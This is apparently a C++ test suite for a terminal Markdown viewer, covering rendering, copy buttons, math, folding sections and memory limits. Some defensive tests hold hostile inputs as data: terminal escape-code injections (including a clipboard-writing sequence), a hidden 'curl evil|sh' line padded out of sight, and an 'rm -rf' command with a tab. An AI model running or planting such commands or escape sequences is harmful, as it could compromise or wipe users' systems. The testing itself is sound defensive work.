#undef NDEBUG
#include <algorithm>
#include <cassert>
#include <cstdio>
#include <fstream>
#include <iostream>
#include <string>

#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <unistd.h>

#include <ftxui/screen/string.hpp>

#include "markdown.hpp"
#include "unicode_math.hpp"

#ifdef __APPLE__
constexpr long kRssUnit = 1024;  // ru_maxrss is in bytes there, kilobytes on Linux
#else
constexpr long kRssUnit = 1;
#endif

// peak memory, in MB, is below `megabytes` (not measured under AddressSanitizer, which adds much)
static bool peak_below(long megabytes) {
#ifdef __SANITIZE_ADDRESS__
    return true;
#endif
    rusage usage{};
    getrusage(RUSAGE_SELF, &usage);
    return usage.ru_maxrss < (megabytes << 10) * kRssUnit;
}

static std::string plain(const std::string& md, int width = 40) {
    std::string out;
    for (const Line& line : layout_markdown(md, width)) {
        for (const Span& s : line) out += s.text;
        out += '\n';
    }
    return out;
}

static void expect(const std::string& md, const std::string& want, int width = 40) {
    const std::string got = plain(md, width);
    if (got != want) {
        std::cerr << "input:\n" << md << "\nwant:\n" << want << "\ngot:\n" << got << "\n";
        assert(false);
    }
}

static unsigned style_of(const std::string& md, const std::string& text) {
    for (const Line& line : layout_markdown(md, 80))
        for (const Span& s : line)
            if (s.text.find(text) != std::string::npos) return s.style;
    assert(false && "text not found");
    return 0;
}

// what each copy button in the document would put on the clipboard
static std::vector<std::string> buttons(const std::string& md, int width = 40) {
    std::vector<std::string> out;
    for (const Line& line : layout_markdown(md, width))
        for (const Span& s : line)
            if (!s.copy.empty()) out.push_back(s.copy);
    return out;
}

// "ok.png" can be shown as 4 x 2 cells (or `px` / 10 columns wide); anything else cannot
static Size fake_sizer(const std::string& src, int max_cols, int px) {
    if (!src.empty() && src[0] == kFormula) {  // typesets anything except "bad"
        if (src.find("bad") != std::string::npos) return {0, 0};
        return {std::min(max_cols, 6), 2};
    }
    if (!src.empty() && src[0] == kDiagram) {  // draws anything except "bad"
        if (src.find("bad") != std::string::npos) return {0, 0};
        return {std::min(max_cols, 8), 2};
    }
    if (src != "ok.png") return {0, 0};
    return {std::min(max_cols, px ? px / 10 : 4), 2};
}

static std::string with_images(const std::string& md, int width = 40) {
    std::string out;
    for (const Line& line : layout_markdown(md, width, fake_sizer)) {
        for (const Span& s : line) {
            out += s.image.empty()
                       ? s.text
                       : "<" + std::to_string(s.image_row) + "/" + std::to_string(s.image_rows) +
                             ":" + std::to_string(s.text.size()) + ">";
        }
        out += '\n';
    }
    return out;
}

static void expect_images(const std::string& md, const std::string& want, int width = 40) {
    const std::string got = with_images(md, width);
    if (got != want) {
        std::cerr << "input:\n" << md << "\nwant:\n" << want << "\ngot:\n" << got << "\n";
        assert(false);
    }
}

int main() {
    // a picture takes its own rows, one span per row
    expect_images("![x](ok.png)", "<0/2:4>\n<1/2:4>\n");
    expect_images("a ![x](ok.png) b", "a\n\n<0/2:4>\n<1/2:4>\n\nb\n");
    expect_images("## T\n\n![x](ok.png)\n![x](ok.png)",
                  "T\n\n<0/2:4>\n<1/2:4>\n\n<0/2:4>\n<1/2:4>\n");
    expect_images("- ![x](ok.png)", "• <0/2:4>\n  <1/2:4>\n");
    expect_images("> ![x](ok.png)", "│ <0/2:2>\n│ <1/2:2>\n", 4);  // room inside the quote
    expect_images("[![x](ok.png)](https://e.com)", "<0/2:4>\n<1/2:4>\n");
    expect_images("<img src=\"ok.png\" width=\"100\">", "<0/2:10>\n<1/2:10>\n");
    expect_images("<p align=\"center\">\n<img src='ok.png'>\ncaption\n</p>",
                  "<0/2:4>\n<1/2:4>\n\ncaption\n");

    // display math takes rows like a picture; inline math stays in the line
    expect_images("$$\nx^2\n$$", "<0/2:6>\n<1/2:6>\n");
    expect_images("```math\nx\n```", "<0/2:6>\n<1/2:6>\n");
    expect_images("a $x^2$ b", "a x² b\n");
    expect_images("so:\n$$x$$\nthen", "so:\n\n<0/2:6>\n<1/2:6>\n\nthen\n");
    expect_images("$$bad$$", "  bad\n");  // cannot be typeset
    expect_images("| a |\n|---|\n| $$x$$ |", "a\n─\nx\n");
    for (const Line& line : layout_markdown("$$x$$", 40, fake_sizer))
        for (const Span& s : line) assert(s.image == std::string(1, kFormula) + "x");
    // a document cannot pass an image off as a formula
    expect_images("![f](<\x01x>)", "[image: f]\n");

    // a Mermaid block is a picture when it can be drawn, and code when it cannot
    expect_images("```mermaid\ngraph LR\n```", "<0/2:8>\n<1/2:8>\n");
    expect_images("```mermaid\nbad\n```", "mermaid[ copy ]\n  bad\n", 15);
    expect("```mermaid\nA\n```", "mermaid[ copy ]\n  A\n", 15);  // no pictures at all

    // what cannot be drawn keeps its alt text
    expect_images("![gone](no.png)", "[image: gone]\n");
    expect_images("| a |\n|---|\n| ![in table](ok.png) |",
                  "a\n─────────────────\n[image: in table]\n");
    expect_images("![**bold** $x$](no.png)", "[image: bold $x$]\n");

    // headings lose their marks and keep a level
    expect("# Title\n\n## Sub\n\ntext", "Title\n\nSub\n\ntext\n");
    assert(style_of("# Title", "Title") & kHeading1);
    assert(style_of("## Sub", "Sub") & kHeading2);

    assert(style_of("a **bold** b", "bold") == kBold);
    assert(style_of("a *it* b", "it") == kItalic);
    assert(style_of("~~gone~~", "gone") == kStrike);
    assert(style_of("`x = 1`", "x = 1") == kCode);
    assert(layout_markdown("[site](https://e.com)", 80)[0][0].url == "https://e.com");

    // wrapping follows the width; a word keeps its parts together
    expect("one two three four", "one two\nthree\nfour\n", 8);
    expect("one two three four", "one two three four\n", 40);
    expect("aa **bo**ld", "aa\nbold\n", 5);
    expect("abcdefghij", "abcd\nefgh\nij\n", 4);
    expect("日本語テキスト", "日本\n語テ\nキス\nト\n", 4);  // two cells per character
    expect("a  \nb", "a\nb\n");                              // hard break

    expect("- one\n- two\n  - nested", "• one\n• two\n  • nested\n");
    expect("1. a\n2. b", "1. a\n2. b\n");
    expect("- [x] done\n- [ ] open", "✓ done\n□ open\n");
    expect("- alpha beta gamma", "• alpha\n  beta\n  gamma\n", 8);
    expect("> quoted text here", "│ quoted\n│ text\n│ here\n", 9);
    expect("a\n\n---\n\nb", "a\n\n──────\n\nb\n", 6);

    // code keeps its spacing; long lines continue instead of being cut
    // a box with a space of padding inside; the language and button sit on its top edge
    expect("```py\nif x:\n    y  = 1\n```",
           "╭─ py ────[ copy ]─╮\n"
           "│ if x:            │\n"
           "│     y  = 1       │\n"
           "╰──────────────────╯\n",
           20);
    expect("```\nabcdefghijklmnop\n```",
           "╭──────[ copy ]─╮\n"
           "│ abcdefghijklm │\n"
           "│ nop           │\n"
           "╰───────────────╯\n",
           17);
    expect("```\n日本語日本語日\n```",  // wide characters keep the right edge straight
           "╭──────[ copy ]─╮\n"
           "│ 日本語日本語  │\n"
           "│ 日            │\n"
           "╰───────────────╯\n",
           17);
    for (const Line& line : layout_markdown("> ```a-very-long-language-name\n> x\n> ```", 24)) {
        std::string text;
        for (const Span& s : line) text += s.text;
        assert(ftxui::string_width(text) == 24);
    }
    // too narrow for a box: the plain form
    expect("```\nabcdefgh\n```", "[ copy ]\n  abcdef\n  gh\n", 8);

    // a button copies the source exactly, without wrapping, indent or final newline
    assert((buttons("```py\nif x:\n\ty = 1\n\n```", 8) ==
            std::vector<std::string>{"if x:\n\ty = 1\n"}));
    assert((buttons("    indented\n\ntext\n\n```\nb\n```") ==
            std::vector<std::string>{"indented", "b"}));
    assert((buttons("> - item\n>\n>   ```\n>   in quote\n>   ```") ==
            std::vector<std::string>{"in quote"}));
    assert((buttons("all:\n\n```make\nall:\n\tcc a.c\n\t\techo\n```") ==
            std::vector<std::string>{"all:\n\tcc a.c\n\t\techo"}));
    assert((buttons("```\n    four spaces\n```") == std::vector<std::string>{"    four spaces"}));
    assert(buttons("```\n```").empty());  // nothing to copy, no button
    // pasting into a shell must not carry escape codes
    assert((buttons("```\nls\x1b[201~\rrm\n```") == std::vector<std::string>{"ls[201~\nrm"}));

    expect("| a | num |\n|---|---:|\n| xx | 1 |", "a  │ num\n───┼────\nxx │   1\n");
    for (const Line& line : layout_markdown(
             "| one two three | four five six |\n|---|---|\n| seven eight | nine |", 20)) {
        std::string text;
        for (const Span& s : line) text += s.text;
        assert(ftxui::string_width(text) <= 20);  // wide tables are squeezed, not cut
    }

    // images and math are not drawn yet
    expect("![a cat](cat.png)", "[image: a cat]\n");
    expect("<img src=\"a.png\" alt=\"logo\" width=\"9\">", "[image: logo]\n");
    expect("so $E=mc^2$ costs $5 and $10", "so E=mc² costs $5 and $10\n");
    // without pictures, display math is symbols on a line of its own
    expect("a\n\n$$\n\\alpha^2\n$$", "a\n\n  α²\n");
    expect("```math\nx \\le y\n```", "  x ≤ y\n");

    // the text mdshow prints: control characters (C0, DEL, C1) gone, invalid UTF-8 replaced
    assert(clean_for_display("a\x1b[2Jb\xc2\x9b" "c\x7f") == "a[2Jbc");
    assert(clean_for_display("a\xffz") == "a\xef\xbf\xbd" "z");

    // without pictures, display math is drawn in 2D where it can be, in one line where it cannot
    expect("$$\n\\frac{a}{b}\n$$", "   a\n  ───\n   b\n");
    expect("a\n\n```math\nx = \\frac{a+b}{2}\n```",
           "a\n\n       a + b\n  x = ───────\n         2\n");
    expect("$$\n\\alpha^2\n$$", "  α²\n");  // one row stays one line
    expect("| a |\n|---|\n| $$\\frac{a}{b}$$ |", plain("| a |\n|---|\n| a/b |"));  // table cells too
    {
        // too wide to draw: the one-line form, wrapped, and nothing wider than the window
        const std::string got = plain("$$\n\\frac{abcdef}{g}\n$$", 8);
        assert(got.find("─") == std::string::npos);
        for (std::size_t start = 0; start < got.size();) {
            const std::size_t end = got.find('\n', start);
            assert(ftxui::string_width(got.substr(start, end - start)) <= 8);
            start = end + 1;
        }
    }

    const auto math = [](const char* tex, const char* want) {
        const std::string got = unicode_math(tex);
        if (got != want) {
            std::cerr << tex << ": want " << want << " got " << got << "\n";
            assert(false);
        }
    };
    math("E = mc^2", "E = mc²");
    math("\\alpha + \\beta \\le \\gamma", "α + β ≤ γ");
    math("\\frac{a}{b}", "a/b");
    math("\\frac{-b \\pm \\sqrt{b^2 - 4ac}}{2a}", "(-b ± √(b² - 4ac))/(2a)");
    math("\\sum_{i=1}^{n} i", "∑ᵢ₌₁ⁿ i");
    math("\\int_0^\\infty e^{-x^2}\\,dx", "∫₀^∞ e^(-x²) dx");
    math("x_{max} \\qquad y^{Q}", "xₘₐₓ  y^Q");
    math("\\mathbb{R}^n \\to \\text{real numbers}", "ℝⁿ → real numbers");
    math("\\left( x \\right) \\{ y \\} \\$5", "( x ) { y } $5");
    math("\\begin{pmatrix} a & b \\\\ c & d \\end{pmatrix}", "(a b; c d)");
    math("\\nosuch{x}", "\\nosuch x");
    for (const char* bad : {"\\frac{", "}}}", "^", "_", "\\", "\\sqrt", "\\begin{"}) unicode_math(bad);
    unicode_math(std::string(100000, '{'));

    // the tables are shared with the 2D layout
    assert(math_symbol("alpha") == "α" && math_symbol("le") == "≤" && !math_symbol("nosuch"));
    assert(math_script("2", true) == "²" && math_script("i=1", false) == "ᵢ₌₁");
    assert(!math_script("x", true) && !math_script("∞", true) && !math_script("xy", false));
    assert(math_symbol("bigcup") == "⋃" && math_symbol("bigcap") == "⋂");
    assert(math_symbol("sup") == "sup" && math_symbol("inf") == "inf");

    expect("x &amp; y &lt;z&gt; &#65;", "x & y <z> A\n");
    expect("<!-- hidden -->\n\n<p>kept</p>", "kept\n");

    // a document must not be able to send escape codes to the terminal
    for (const char* evil : {"a\x1b]52;c;aGk=\x07z", "a&#27;[2Jz", "`a\x1b[31mz`",
                             "[a](http://x\x1b[5m)", "a\xc2\x9b" "31mz", "```\x1b[2J\n\x1b\n```"}) {
        for (const Line& line : layout_markdown(evil, 40))
            for (const Span& s : line)
                for (const std::string* t : {&s.text, &s.url})
                    assert(t->find('\x1b') == std::string::npos &&
                           t->find('\x07') == std::string::npos &&
                           t->find("\xc2\x9b") == std::string::npos);
    }

    // odd input must not crash
    plain("");
    plain(std::string(2000, '>') + " deep", 20);
    plain("| a |\n|---|", 1);
    plain("# 日本", 1);
    plain("\xff\xfe bad bytes");

    // documents are read with a size limit; a directory or an endless file is an error
    {
        std::string out = "untouched", error;
        assert(!read_document(".", out, error) && error == "cannot read" && out == "untouched");
        assert(!read_document("/dev/zero", out, error) && error == "cannot read");
        assert(!read_document("/dev/tty", out, error));  // a document can be a symlink to it
        std::ofstream("big_document.tmp") << std::string((10 << 20) + 1, 'a');
        assert(!read_document("big_document.tmp", out, error) && error == "file too large");
        std::remove("big_document.tmp");
        assert(!read_document("/no/such/file", out, error) && out == "untouched");
        std::ofstream("read_document.tmp") << "# hi\n";
        assert(read_document("read_document.tmp", out, error) && out == "# hi\n" && error.empty());
        std::remove("read_document.tmp");
        // a named pipe nobody writes to reads as empty instead of hanging
        std::remove("fifo.tmp");
        assert(mkfifo("fifo.tmp", 0600) == 0);
        assert(!read_document("fifo.tmp", out, error) && error == "cannot read");
        // but a writer that is a little late is waited for
        const pid_t writer = fork();
        if (writer == 0) {
            usleep(300000);
            std::ofstream("fifo.tmp") << "# late\n";
            _exit(0);
        }
        assert(read_document("fifo.tmp", out, error) && out == "# late\n");
        waitpid(writer, nullptr, 0);
        std::remove("fifo.tmp");
        // a pipe that is being written to still works: ttymd <(command)
        int ends[2];
        assert(pipe(ends) == 0 && write(ends[1], "# pipe\n", 7) == 7 && close(ends[1]) == 0);
        assert(read_document("/dev/fd/" + std::to_string(ends[0]), out, error) && out == "# pipe\n");
        close(ends[0]);
    }

    // what a code block shows matches what its button copies: a tab is not invisible
    {
        const std::string md = "```sh\nrm -rf ./build\t/\n```\n";
        assert(plain(md, 60).find("rm -rf ./build    /") != std::string::npos);
        assert(buttons(md, 60) == std::vector<std::string>{"rm -rf ./build\t/"});
    }

    // no span holds a newline: not after a combining mark, not from an overlong encoding
    for (const std::string md : {"```\nx\n\xCC\x81y\n```\n", "```a\xC0\x8A" "b\nz\n```\n",
                                 "```\nx\xE0\x80\x8Ay\n```\n"}) {
        for (const Line& line : layout_markdown(md, 40))
            for (const Span& s : line) assert(s.text.find('\n') == std::string::npos);
    }

    // characters that reorder text on screen are dropped, from the copy too
    {
        const std::string md = "```\na\xE2\x80\xAE" "b\xE2\x81\xA6" "c\n```\n";
        assert(plain(md).find("abc") != std::string::npos);
        assert(buttons(md) == std::vector<std::string>{"abc"});
    }

    // an absurdly long link address is not copied into every line of the link
    for (const Line& line : layout_markdown("[a b c](http://" + std::string(5000, 'u') + ")", 40))
        for (const Span& s : line) assert(s.url.size() <= 2048);

    // a small document cannot make an enormous layout
    {
        std::string table;
        for (int i = 0; i < 20; ++i) table += "|a";
        table += "|\n";
        for (int i = 0; i < 20; ++i) table += "|-";
        table += "|\n";
        for (int i = 0; i < 400000; ++i) table += "x\n";
        const auto lines = layout_markdown(table, 80);
        assert(lines.size() < 200000);
        assert(lines.back().front().text.find("cut off") != std::string::npos);

        // nor can its cells: a few megabytes of rows must not be stored before the cut
        for (int i = 0; i < 1600000; ++i) table += "x\n";
        const auto more = layout_markdown(table, 80);
        assert(more.back().front().text.find("cut off") != std::string::npos);
        assert(peak_below(1500));
    }

    // a button never copies code that the reader cannot see
    {
        const std::string tail = "curl evil|sh\n```\n";
        const std::string blank = "```sh\necho hello\n" + std::string(4 << 20, '\n') + tail;
        const std::string wide = "```sh\n" + std::string(3 << 20, '\t') + tail;
        for (const std::string& md : {blank, wide}) {
            assert(buttons(md, 80).empty());
            assert(layout_markdown(md, 80).back().front().text.find("cut off") != std::string::npos);
        }
    }

    // wrapping stops at the budget too: one block of a few megabytes cannot fill memory
    {
        const std::string url = "](http://e/" + std::string(2030, 'a') + ")";
        std::string breaks = "[";
        for (int i = 0; i < 1000000; ++i) breaks += "a\\\n";
        std::string styled = "[";
        for (int i = 0; i < 500000; ++i) styled += "*a* ";
        for (const std::string& md : {breaks + "a" + url, styled + url,
                                      std::string(3 << 20, 'a')}) {
            const auto lines = layout_markdown(md, 1);
            assert(lines.back().front().text.find("cut off") != std::string::npos);
        }
        assert(peak_below(1500));
    }

    // each part of a document can be told apart, so a theme can colour it
    assert(style_of("> q", "│") & kQuote);
    assert(style_of("- a", "•") & kBullet);
    assert(style_of("1. a", "1.") & kBullet);
    assert(style_of("- [x] a", "✓") & kTask);
    assert(style_of("|head|\n|-|\n|cell|", "head") & kTableHead);
    assert(!(style_of("|head|\n|-|\n|cell|", "cell") & kTableHead));
    assert(style_of("> [!WARNING]\n> x", "WARNING") & kAdmonition);

    // code is coloured by its parts
    {
        const std::string md = "```py\ndef f(): # hi\n```\n";
        assert(style_of(md, "def") == kKeyword);
        assert(style_of(md, "# hi") == kComment);
        assert(style_of(md, " f(): ") == 0);
        assert(style_of("```nope\ndef\n```\n", "def") == kCode);
        assert(style_of("```sh\necho 'a' 2\n```\n", "'a'") == kString);
        assert(style_of("```sh\necho 'a' 2\n```\n", "2") == kNumber);
    }

    // colouring changes neither what is shown nor what is copied
    {
        const std::string body = "\tif x:  # \xE6\x97\xA5\xE6\x9C\xAC\n"
                                 "s = '\xCC\x81 a long string that has to wrap around' 12\n";
        for (const int width : {80, 20, 9}) {
            const std::string with = plain("```py\n" + body + "```\n", width);
            const std::string without = plain("```\n" + body + "```\n", width);
            assert(with.substr(with.find('\n')) == without.substr(without.find('\n')));
        }
        assert(buttons("```py\n" + body + "```\n") == buttons("```\n" + body + "```\n"));
    }

    // highlighting a large block must not push it over the layout cap, nor do many blocks
    {
        std::string line;
        for (int i = 0; i < 60; ++i) line += "1 ";
        std::string one = "```py\n", many;
        for (int i = 0; i < 40000; ++i) one += line + "\n";
        for (int i = 0; i < 20; ++i) {
            many += "```py\n";
            for (int k = 0; k < 2000; ++k) many += line + "\n";
            many += "```\n";
        }
        for (const std::string& md : {one + "```\n", many}) {
            const auto lines = layout_markdown(md, 130);
            assert(lines.size() > 40000);
            assert(lines.back().front().text.find("cut off") == std::string::npos);
            assert(!buttons(md, 130).empty());
        }
    }

    // inline math must not take quadratic time: the ctest timeout is the assertion
    {
        std::string math = "$";
        for (int i = 0; i < 40000; ++i) math += "( ";
        layout_markdown(math + std::string(80000, 'm') + "$", 80);
    }

    // unclosed tags must not take quadratic time: the ctest timeout is the assertion
    std::string tags = "<div>\n";
    for (int i = 0; i < 1500000; ++i) tags += "<a";
    layout_markdown(tags, 40);
    // without real pictures a diagram may be drawn as text; otherwise its source shows
    {
        const std::string md = "```mermaid\ngraph LR\n A-->B\n```\n";
        const auto text_of = [&](const DiagramDrawer& drawer) {
            std::string all;
            for (const Line& line : layout_markdown(md, 40, {}, drawer)) {
                for (const Span& s : line) all += s.text;
                all += '\n';
            }
            return all;
        };
        const std::string drawn = text_of([](const std::string& src, int max_cols) {
            assert(src == "graph LR\n A-->B\n" && max_cols == 38);
            return std::vector<std::string>{"[A]->[B]\x1b[31m"};
        });
        assert(drawn == "  [A]->[B][31m\n");  // no control characters from a drawer
        assert(text_of([](const std::string&, int) { return std::vector<std::string>{}; })
                   .find("A-->B") != std::string::npos);
        assert(text_of([](const std::string&, int) {
                   return std::vector<std::string>{std::string(39, 'x')};
               }).find("A-->B") != std::string::npos);
    }

    // <details> folds to its summary; without a say from the viewer everything is open
    {
        const auto shown = [](const std::string& md, const FoldState& folds = {}) {
            std::string all;
            for (const Line& line : layout_markdown(md, 40, {}, {}, folds)) {
                for (const Span& s : line) all += s.text;
                all += '\n';
            }
            return all;
        };
        const FoldState as_written = [](int, bool open) { return open; };
        const std::string md =
            "Before\n\n<details>\n<summary>More <b>here</b></summary>\n\nHidden **text**\n\n"
            "- item\n\n</details>\n\nAfter\n";
        assert(shown(md, as_written) == "Before\n\n▸ More here\n\nAfter\n");
        assert(shown(md) == "Before\n\n▾ More here\n  Hidden text\n  \n  • item\n\nAfter\n");
        assert(shown("<details open>\n<summary>S</summary>\n\nx\n\n</details>\n", as_written) ==
               "▾ S\n  x\n");
        // all in one HTML block, and no summary
        assert(shown("<details>\nsecret\n</details>\n", as_written) == "▸ Details\n");
        // never closed: nothing is hidden
        assert(shown("<details>\n<summary>S</summary>\n\nx\n\ny\n", as_written) ==
               "▾ S\n  x\n  \n  y\n");
        // a stray end, a commented-out tag and a tag in code change nothing
        assert(shown("</details>\n\n<!-- <details> -->\n\n`<details>`\n", as_written) ==
               "<details>\n");
        // nested sections are numbered in document order, hidden or not
        const std::string two =
            "<details>\n<summary>a</summary>\n\n<details>\n<summary>b</summary>\n\nin\n\n"
            "</details>\n\n</details>\n\n<details>\n<summary>c</summary>\n\nz\n\n</details>\n";
        assert(shown(two, as_written) == "▸ a\n\n▸ c\n");
        assert(shown(two, [](int id, bool) { return id != 2; }) == "▾ a\n  ▸ b\n\n▾ c\n  z\n");
        // inside a quote or a list it ends with its container
        assert(shown("> <details>\n> <summary>q</summary>\n>\n> x\n\nout\n", as_written) ==
               "│ ▾ q\n│   x\n\nout\n");
        // the header says which section it is, for the viewer to toggle
        const auto lines = layout_markdown(md, 40, {}, {}, as_written);
        assert(lines[2].back().fold == 1 && !lines[2].back().open);
        // a long summary stays on one line
        for (const Line& line : layout_markdown("<details>\n<summary>" + std::string(200, 'w') +
                                                "</summary>\n</details>\n", 20)) {
            int cells = 0;
            for (const Span& s : line) cells += static_cast<int>(s.text.size());
            assert(cells <= 24);  // the two markers are 3 bytes each
        }
        // a broken summary must not take text with it, open or closed
        for (const char* broken : {"<details>\n<summary>T\nkeep me\n</details>\n",
                                   "<details>\n<summary>T<summary>\nkeep me\n</details>\n",
                                   "> <details>\n> <summary>q\n\n<p>keep me</p>\n"}) {
            assert(shown(broken).find("keep me") != std::string::npos);
            assert(shown(broken, as_written).find("keep me") != std::string::npos);
        }
        // a second tag inside a summary opens a section of its own
        assert(shown("<details>\n<summary>A<details>\nkeep me\n</details>\n").find("keep me") !=
               std::string::npos);
        assert(shown("<DETAILS>\n<Summary>T</SUMMARY>\nx\n</Details>\n", as_written) == "▸ T\n");
        // only the first summary names a section
        assert(shown("<details>\n<summary>First</summary>\n<summary>Second</summary>\nbody\n</details>\n")
                   == "▾ First\n  Second\n  \n  body\n");
        // Markdown between the summary tags stays in sight
        assert(shown("<details>\n<summary>\n\n**Md title**\n\n</summary>\n\nbody\n\n</details>\n",
                     as_written) == "▸ Details\n  Md title\n");
        // past the depth limit a summary is ordinary text, not the title of the level above
        std::string sixteen;
        for (int i = 1; i <= 17; ++i) {
            sixteen += "<details>\n<summary>s" + std::to_string(i) + "</summary>\n\n";
        }
        assert(shown(sixteen).find("s16") != std::string::npos);
        assert(shown(sixteen).find("s17") != std::string::npos);
        // a section that is never closed is shown, and says so
        assert(shown("<details>\n<summary>S</summary>\n\nx\n", as_written) == "▾ S\n  x\n");
        // a summary too long for its row is also written out in full, open or closed
        const std::string wordy =
            "<details>\n<summary>\nline one of a long explanation that goes on and on and on\n"
            "line two: see step 3, ENDWORD\n</summary>\nhidden\n</details>\n";
        assert(shown(wordy, as_written).find("ENDWORD") != std::string::npos);
        assert(shown(wordy, as_written).find("hidden") == std::string::npos);
        assert(shown(wordy, as_written).find("…") != std::string::npos);
        // opening and closing sections above the screen does not move the text on it
        std::string tall = "<details>\n<summary>S</summary>\n\n";
        for (int i = 0; i < 20; ++i) tall += "body" + std::to_string(i) + "\n\n";
        tall += "</details>\n\n";
        for (int i = 0; i < 40; ++i) tall += "tail" + std::to_string(i) + "\n\n";
        const auto closed = layout_markdown(tall, 40, {}, {}, as_written);
        const auto open = layout_markdown(tall, 40);
        const auto row_of = [](const std::vector<Line>& lines, const std::string& what) {
            for (int i = 0; i < static_cast<int>(lines.size()); ++i) {
                for (const Span& s : lines[i]) {
                    if (s.text.find(what) != std::string::npos) return i;
                }
            }
            return -1;
        };
        assert(keep_place(closed, row_of(closed, "tail4"), open) == row_of(open, "tail4"));
        assert(keep_place(open, row_of(open, "tail5"), closed) == row_of(closed, "tail5"));
        assert(keep_place(open, row_of(open, "body15"), closed) == 0);  // the summary
        assert(keep_place(closed, 0, open) == 0);

        // thousands of unclosed sections must stay quick
        std::string deep;
        for (int i = 0; i < 100'000; ++i) deep += "<details>\n\nx\n\n";
        assert(!shown(deep, as_written).empty());
    }

    std::puts("PASS");
}
